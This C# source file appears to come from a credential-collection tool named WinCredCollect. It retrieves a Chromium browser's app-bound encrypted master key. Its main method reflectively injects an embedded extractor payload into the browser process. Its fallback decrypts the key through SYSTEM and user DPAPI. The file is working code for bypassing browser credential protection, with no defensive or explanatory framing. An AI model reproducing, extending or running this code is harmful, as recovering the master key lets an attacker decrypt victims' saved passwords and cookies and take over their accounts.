using System;
using System.Diagnostics;
using System.IO;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using WinCredCollect.Browser;
using WinCredCollect.Core;
using WinCredCollect.Native;

namespace WinCredCollect.Crypto.Abe
{
    public static class AbeRetriever
    {
        private const string EnvEncKeyB64 = "HBD_ABE_ENC_B64";

        public static byte[] RetrieveV20(string localStateJson, BrowserConfig cfg)
        {
            if (cfg == null || !cfg.WindowsAbe) return null;

            byte[] encKey;
            try { encKey = LoadEncryptedKey(localStateJson); }
            catch (Exception ex)
            {
                Log.Debug("abe: no app_bound key: {0}", ex.Message);
                return null;
            }
            if (encKey == null) return null;

            // Primary: reflective inject into browser (HBD path)
            try
            {
                var payload = LoadPayload();
                if (payload != null && payload.Length > 0)
                {
                    var exe = ResolveBrowserExe(cfg);
                    if (!string.IsNullOrEmpty(exe) && File.Exists(exe))
                    {
                        var key = ReflectiveInjector.Inject(exe, payload, Convert.ToBase64String(encKey));
                        if (key != null && key.Length == 32)
                        {
                            Log.Info("abe: retrieved {0} master key via reflective injection", cfg.Key);
                            return key;
                        }
                    }
                    else
                        Log.Warn("abe: browser exe not found for {0}", cfg.Key);
                }
                else
                    Log.Debug("abe: payload not embedded; skip injection");
            }
            catch (Exception ex)
            {
                Log.Warn("abe: injection failed for {0}: {1}", cfg.Key, ex.Message);
            }

            // Fallback: GodInfo-style SYSTEM+User DPAPI
            try
            {
                var key = DoubleStepDpapi.DecryptV20Key(encKey);
                if (key != null && key.Length == 32)
                {
                    Log.Info("abe: retrieved {0} master key via double-step DPAPI fallback", cfg.Key);
                    return key;
                }
            }
            catch (Exception ex)
            {
                Log.Debug("abe: DPAPI fallback failed: {0}", ex.Message);
            }

            return null;
        }

        private static byte[] LoadEncryptedKey(string json)
        {
            var b64 = ChromiumMasterKey.ExtractJsonString(json, "app_bound_encrypted_key");
            if (string.IsNullOrEmpty(b64)) return null;
            var decoded = Convert.FromBase64String(b64);
            if (decoded.Length <= 4) return null;
            if (decoded[0] != (byte)'A' || decoded[1] != (byte)'P' || decoded[2] != (byte)'P' || decoded[3] != (byte)'B')
                throw new InvalidOperationException("unexpected APPB prefix");
            var key = new byte[decoded.Length - 4];
            Buffer.BlockCopy(decoded, 4, key, 0, key.Length);
            return key;
        }

        private static byte[] LoadPayload()
        {
            var asm = Assembly.GetExecutingAssembly();
            foreach (var name in asm.GetManifestResourceNames())
            {
                if (name.IndexOf("abe_extractor_amd64", StringComparison.OrdinalIgnoreCase) >= 0)
                {
                    using (var s = asm.GetManifestResourceStream(name))
                    {
                        if (s == null) return null;
                        using (var ms = new MemoryStream())
                        {
                            s.CopyTo(ms);
                            return ms.ToArray();
                        }
                    }
                }
            }
            // Also try sidecar file next to exe / Resources
            var candidates = new[]
            {
                Path.Combine(AppDomain.CurrentDomain.BaseDirectory, "abe_extractor_amd64.bin"),
                Path.Combine(AppDomain.CurrentDomain.BaseDirectory, "Resources", "abe_extractor_amd64.bin"),
                Path.Combine(Path.GetDirectoryName(Assembly.GetExecutingAssembly().Location) ?? "", "Resources", "abe_extractor_amd64.bin")
            };
            foreach (var c in candidates)
            {
                if (File.Exists(c)) return File.ReadAllBytes(c);
            }
            return null;
        }

        public static string ResolveBrowserExe(BrowserConfig cfg)
        {
            if (cfg.InstallFallbacks != null)
            {
                foreach (var f in cfg.InstallFallbacks)
                {
                    var expanded = Environment.ExpandEnvironmentVariables(f);
                    if (File.Exists(expanded)) return expanded;
                }
            }
            if (!string.IsNullOrEmpty(cfg.ExeName))
            {
                try
                {
                    using (var key = Microsoft.Win32.Registry.LocalMachine.OpenSubKey(@"SOFTWARE\Microsoft\Windows\CurrentVersion\App Paths\" + cfg.ExeName))
                    {
                        var p = key?.GetValue(null) as string;
                        if (!string.IsNullOrEmpty(p) && File.Exists(p)) return p;
                    }
                }
                catch { /* ignore */ }
            }
            return null;
        }
    }
}
